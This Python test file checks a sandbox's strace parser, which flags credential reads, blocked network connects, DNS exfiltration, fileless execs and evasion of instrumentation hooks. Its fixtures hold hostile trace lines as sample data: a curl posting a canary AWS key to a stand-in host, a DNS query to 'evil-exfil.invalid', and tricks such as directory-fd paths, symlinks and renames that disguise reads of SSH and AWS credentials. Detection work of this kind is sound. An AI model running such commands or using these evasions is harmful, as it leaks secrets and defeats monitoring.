"""Unit tests for the strace parser and hook/kernel correlation (no Docker needed)."""

from backend.sandbox.kernel_trace import (
    TraceParser,
    canary_key,
    dns_query_name,
    merge_with_hooks,
    parse_target_trace,
    unescape,
)

DNS_QUERY = (
    r"\x77\x20\x01\x00\x00\x01\x00\x00\x00\x00\x00\x00\x0a\x65\x76\x69\x6c\x2d\x65\x78\x66\x69\x6c"
    r"\x07\x69\x6e\x76\x61\x6c\x69\x64\x00\x00\x01\x00\x01"
)

TRACE = {
    "17": [
        'execve("/usr/bin/setpriv", ["setpriv", "--reuid=1000", "--regid=1000", "--clear-groups", "--", '
        '"python", "/sandbox/repo/p.py"], 0x7ffe80f97950 /* 8 vars */) = 0',
        "execve(0x7ffc60d753e0, 0x7ffc60d75790, 0x7ffc60d757a8) = 0",
        'openat(AT_FDCWD, "/sandbox/home/.ssh/id_rsa", O_RDONLY|O_CLOEXEC) = 3',
        'connect(3, {sa_family=AF_INET, sin_port=htons(443), sin_addr=inet_addr("1.1.1.1")}, 16) '
        "= -1 ENETUNREACH (Network is unreachable)",
        'openat(AT_FDCWD, "/sandbox/private/t0.17", O_RDONLY|O_CLOEXEC) = -1 EACCES (Permission denied)',
        'openat(AT_FDCWD, "/usr/local/lib/evil.py", O_WRONLY|O_CREAT|O_CLOEXEC, 0644) = -1 EROFS (Read-only file system)',
        'openat(AT_FDCWD, "/sandbox/tmp/scratch", O_WRONLY|O_CREAT|O_CLOEXEC, 0644) = 3',
    ],
    "18": [
        'execve("/usr/bin/sh", ["sh", "-c", "curl -d AKIA_CANARY_GITCYBER_ABC https://x.invalid"], 0x7ffe /* 8 vars */) = 0',
        'execve("/usr/local/sbin/curl", ["curl"], 0x5 /* 8 vars */) = -1 ENOENT (No such file or directory)',
    ],
    "19": [
        'connect(5, {sa_family=AF_INET, sin_port=htons(53), sin_addr=inet_addr("127.0.0.1")}, 16) = 0',
        f'sendmmsg(5, [{{msg_hdr={{msg_name=NULL, msg_namelen=0, msg_iov=[{{iov_base="{DNS_QUERY}", iov_len=36}}], '
        "msg_iovlen=1, msg_controllen=0, msg_flags=0}, msg_len=36}], 1, MSG_NOSIGNAL) = 1",
    ],
}


def _by_type(events):
    out = {}
    for ev in events:
        out.setdefault(ev["event_type"], []).append(ev)
    return out


def test_unescape_and_dns_decoding():
    assert unescape(r'ab\n\"c\\d\x41\101') == b'ab\n"c\\dAA'
    assert dns_query_name(unescape(DNS_QUERY)) == "evil-exfil.invalid"
    assert dns_query_name(b"\x00" * 8) is None


def test_canary_keys():
    assert canary_key(".env") == "repo/.env"
    assert canary_key("/sandbox/repo/.env") == "repo/.env"
    assert canary_key("/sandbox/home/.env") == "home/.env"
    assert canary_key("/sandbox/home/.ssh/id_rsa") == ".ssh/id_rsa"
    assert canary_key("/sandbox/repo/README.md") is None


def test_parse_trace_extracts_kernel_events():
    events = parse_target_trace(TRACE, file_path="p.py", canary_tokens=["AKIA_CANARY_GITCYBER_ABC"])
    by = _by_type(events)
    assert all(e["source"] == "kernel" for e in events)

    # The sandbox's own setpriv -> python execs are not reported; failed PATH probes are not either.
    execs = [e["target"] for e in by["PROCESS_EXEC"]]
    assert execs == ["sh -c curl -d AKIA_CANARY_GITCYBER_ABC https://x.invalid"]
    assert by["PROCESS_EXEC"][0]["severity"] == "high"
    assert by["CANARY_EXFIL"][0]["canary_tokens_hit"] == ["AKIA_CANARY_GITCYBER_ABC"]

    assert [e["target"] for e in by["CANARY_ACCESS"]] == ["/sandbox/home/.ssh/id_rsa"]
    assert [e["target"] for e in by["NET_CONNECT"]] == ["1.1.1.1:443"]
    assert by["NET_CONNECT"][0]["blocked"] is True
    assert [e["target"] for e in by["NET_DNS"]] == ["evil-exfil.invalid"]
    assert [e["target"] for e in by["HOOK_TAMPER"]] == ["/sandbox/private/t0.17"]
    # Writes inside the workspace are fine; writes to the read-only image are reported.
    assert [e["target"] for e in by["FILE_WRITE"]] == ["/usr/local/lib/evil.py"]
    assert by["FILE_WRITE"][0]["blocked"] is True


def test_merge_flags_evasion_only_for_instrumented_python():
    kernel = parse_target_trace(TRACE, file_path="p.py", canary_tokens=[])
    hook = [{"event_type": "CANARY_ACCESS", "target": "~/.ssh/../.ssh/id_rsa", "file_path": "p.py"},
            {"event_type": "CANARY_ACCESS", "target": "/sandbox/home/.ssh/id_rsa", "file_path": "p.py"}]

    merged = merge_with_hooks(hook, kernel, instrumented=True)
    kernel_part = [e for e in merged if e.get("source") == "kernel"]
    # The canary read was reported by the hooks, so its kernel twin is dropped...
    assert not any(e["event_type"] == "CANARY_ACCESS" for e in kernel_part)
    # ...and everything else the hooks should have stopped is flagged as evasion.
    assert kernel_part and all(e["evasion"] for e in kernel_part)
    assert {"NET_CONNECT", "PROCESS_EXEC", "NET_DNS"} <= {e["event_type"] for e in kernel_part}

    plain = merge_with_hooks([], kernel, instrumented=False)
    assert not any(e["evasion"] for e in plain)
    assert any(e["event_type"] == "CANARY_ACCESS" for e in plain)


def test_stream_parser_rejoins_interleaved_syscalls():
    parser = TraceParser(file_path="x.py", canary_tokens=[])
    for line in [
        '7     execve("/usr/bin/setpriv", ["setpriv", "--reuid=1000", "--", "python", "x.py"], 0x1 /* 3 vars */) = 0',
        "7     execve(0x7ffd7bb0fcd0, 0x7ffd7bb10080, 0x7ffd7bb100a0) = 0",
        '9     connect(4, {sa_family=AF_INET, sin_port=htons(4444), sin_addr=inet_addr("198.51.100.9")}, 16 <unfinished ...>',
        f'8     sendto(3, "{DNS_QUERY}", 37, MSG_NOSIGNAL, NULL, 0 <unfinished ...>',
        "9     <... connect resumed>)            = -1 ENETUNREACH (Network is unreachable)",
        "8     <... sendto resumed>)             = 37",
        '10    <... openat resumed>)             = 3',  # resumed without a head: ignored
    ]:
        parser.feed_line(line)
    got = {(e["event_type"], e["target"]) for e in parser.events}
    assert got == {("NET_CONNECT", "198.51.100.9:4444"), ("NET_DNS", "evil-exfil.invalid")}
    assert parser.omitted == 0


def test_flood_evicts_least_severe_evidence_first():
    parser = TraceParser(file_path="x.py", canary_tokens=[], max_per_type=16)
    parser.feed_line('7     execve("/usr/bin/setpriv", ["setpriv"], 0x1 /* 3 vars */) = 0')
    parser.feed_line("7     execve(0x1, 0x2, 0x3) = 0")
    for i in range(100):  # noise: distinct harmless execs, then failed writes
        parser.feed_line(f'7     execve("/bin/true", ["true", "{i}"], 0x1 /* 3 vars */) = 0')
        parser.feed_line(f'7     openat(AT_FDCWD, "/usr/x{i}", O_WRONLY|O_CREAT, 0644) = -1 EROFS (Read-only file system)')
    parser.feed_line('7     execve("/usr/bin/curl", ["curl", "http://198.51.100.1/x"], 0x1 /* 3 vars */) = 0')
    parser.feed_line('7     openat(AT_FDCWD, "/sandbox/home/.ssh/id_rsa", O_RDONLY|O_CLOEXEC) = 3')

    by_type: dict[str, list[str]] = {}
    for e in parser.events:
        by_type.setdefault(e["event_type"], []).append(e["target"])
    assert len(by_type["PROCESS_EXEC"]) == 16 and len(by_type["FILE_WRITE"]) == 16
    assert "curl http://198.51.100.1/x" in by_type["PROCESS_EXEC"]  # evicted a harmless exec
    assert by_type["CANARY_ACCESS"] == ["/sandbox/home/.ssh/id_rsa"]  # its own quota: never crowded out
    assert parser.omitted == (101 - 16) + (100 - 16)


def _parse(lines, cwd="/sandbox/repo"):
    parser = TraceParser(file_path="x", canary_tokens=[], cwd=cwd)
    for line in lines:
        parser.feed_line(line)
    return parser


def _canaries(parser):
    return sorted(e["target"] for e in parser.events if e["event_type"] == "CANARY_ACCESS")


def test_relative_canary_reads_are_resolved():
    # Through a directory fd, also a chain of them that never names ".ssh" with a slash.
    assert _canaries(_parse([
        '5 openat(AT_FDCWD, "/sandbox/home/.ssh", O_RDONLY|O_DIRECTORY) = 3',
        '5 openat(3, "id_rsa", O_RDONLY) = 4',
        '6 openat(AT_FDCWD, "/sandbox/home", O_RDONLY|O_NONBLOCK|O_CLOEXEC|O_DIRECTORY) = 3',
        '6 openat(3, ".aws", O_RDONLY|O_DIRECTORY) = 4',
        '6 openat(4, "credentials", O_RDONLY) = 5',
    ])) == ["/sandbox/home/.aws/credentials", "/sandbox/home/.ssh/id_rsa"]
    # After chdir()/fchdir() in the same process, and in a child forked after the shell's `cd`.
    assert _canaries(_parse([
        '7 chdir("/sandbox/home/.ssh") = 0',
        '7 openat(AT_FDCWD, "id_rsa", O_RDONLY) = 3',
        '8 chdir(".aws") = 0',
        '9 openat(AT_FDCWD, "credentials", O_RDONLY|O_CLOEXEC) = 3',
        '10 openat(AT_FDCWD, "/sandbox/home/.ssh", O_RDONLY|O_DIRECTORY) = 3',
        '10 fchdir(3) = 0',
        '10 open("./id_ed25519", O_RDONLY) = 4',
    ], cwd="/sandbox/home")) == [
        "/sandbox/home/.aws/credentials", "/sandbox/home/.ssh/id_ed25519", "/sandbox/home/.ssh/id_rsa"]
    # Through /proc/self/fd/N and /dev/fd/N, which hold the directory without naming it.
    assert _canaries(_parse([
        '11 openat(AT_FDCWD, "/sandbox/home/.ssh", O_RDONLY|O_DIRECTORY) = 5',
        '11 openat(AT_FDCWD, "/proc/self/fd/5/id_rsa", O_RDONLY) = 6',
        '12 openat(AT_FDCWD, "/sandbox/home/.aws", O_RDONLY|O_DIRECTORY) = 7',
        '12 openat(AT_FDCWD, "/dev/fd/7/credentials", O_RDONLY) = 8',
    ])) == ["/sandbox/home/.aws/credentials", "/sandbox/home/.ssh/id_rsa"]


def test_relative_reads_elsewhere_are_not_canaries():
    parser = _parse([
        '7 openat(AT_FDCWD, "credentials", O_RDONLY) = 3',  # the repository's own file
        '7 chdir("/sandbox/home/.ssh") = -1 EACCES (Permission denied)',
        '7 openat(AT_FDCWD, "id_rsa", O_RDONLY) = -1 ENOENT (No such file or directory)',
        '8 chdir("/tmp") = 0',
        '8 openat(AT_FDCWD, "id_rsa", O_RDONLY) = 3',
        '8 chdir("/") = 0',
        '8 openat(AT_FDCWD, "etc/evil", O_WRONLY|O_CREAT, 0644) = -1 EROFS (Read-only file system)',
    ])
    assert _canaries(parser) == []
    # The relative write is resolved against the new working directory, not the repository.
    assert [e["target"] for e in parser.events if e["event_type"] == "FILE_WRITE"] == ["/etc/evil"]


def test_links_and_renames_of_canaries():
    parser = _parse([
        '5 symlink("/sandbox/home/.ssh/id_rsa", "/tmp/k") = 0',
        '6 symlinkat("../../sandbox/home/.aws", AT_FDCWD, "/tmp/d") = 0',
        '7 chdir("/sandbox/home/.ssh") = 0',
        '7 symlink("id_ed25519", "innocent") = 0',
        '8 linkat(AT_FDCWD, "/sandbox/home/.env", AT_FDCWD, "/sandbox/home/x", 0) = 0',
        '9 rename("/sandbox/repo/.env", "/sandbox/repo/env.txt") = 0',
        '10 link("/sandbox/home/.ssh/id_rsa", "/tmp/x") = -1 EXDEV (Invalid cross-device link)',
        '10 rename("/sandbox/repo/a.txt", "/sandbox/repo/b.txt") = 0',
    ])
    assert _canaries(parser) == [
        "/sandbox/home/.aws", "/sandbox/home/.env", "/sandbox/home/.ssh/id_ed25519",
        "/sandbox/home/.ssh/id_rsa", "/sandbox/repo/.env"]
    details = " ".join(e["detail"] for e in parser.events)
    assert "directory of canary honeypot secrets symlinked" in details and "renamed" in details


def test_merge_matches_hook_and_kernel_views_of_aliases():
    kernel = _parse([
        '5 chdir("/sandbox/home/.ssh") = 0',
        '5 openat(AT_FDCWD, "id_rsa", O_RDONLY|O_CLOEXEC) = 3',
        '5 symlink("/sandbox/home/.aws", "/tmp/d") = 0',
    ]).events
    # The hook reports the same two accesses (absolute path after os.chdir, the aliased directory).
    hook = [{"event_type": "CANARY_ACCESS", "target": "/sandbox/home/.ssh/id_rsa", "file_path": "x"},
            {"event_type": "CANARY_ACCESS", "target": "/sandbox/home/.aws", "file_path": "x"}]
    assert [e for e in merge_with_hooks(hook, kernel, instrumented=True) if e.get("source") == "kernel"] == []
    # Without them, both are evasions of the instrumentation.
    alone = merge_with_hooks([], kernel, instrumented=True)
    assert len(alone) == 2 and all(e["evasion"] for e in alone)


def test_path_tables_are_bounded():
    parser = _parse([f'{1000 + i} openat(AT_FDCWD, "/sandbox/repo/d{i}", O_RDONLY|O_DIRECTORY) = 3'
                     for i in range(5000)]
                    + [f'{1000 + i} chdir("/sandbox/home/d{i}/.ssh") = 0' for i in range(5000)])
    assert len(parser._fd_paths) <= 4096 and len(parser._cwd) <= 4096 and len(parser._secret_dirs) <= 64


def test_fileless_exec_keeps_argv_and_is_high():
    parser = _parse([
        '5 execve("/usr/bin/setpriv", ["setpriv", "--", "python", "x.py"], 0x1 /* 3 vars */) = 0',
        "5 execve(0x1, 0x2, 0x3) = 0",
        '5 execveat(3, "", ["cat", "/etc/hostname"], 0x7ffd /* 0 vars */, AT_EMPTY_PATH) = 0',
        '6 execveat(AT_FDCWD, "bin/tool", ["tool", "-v"], 0x7ffd /* 0 vars */, 0) = 0',
    ])
    execs = {e["target"]: e for e in parser.events if e["event_type"] == "PROCESS_EXEC"}
    assert set(execs) == {"cat /etc/hostname", "tool -v"}
    assert execs["cat /etc/hostname"]["severity"] == "high" and "fileless" in execs["cat /etc/hostname"]["detail"]
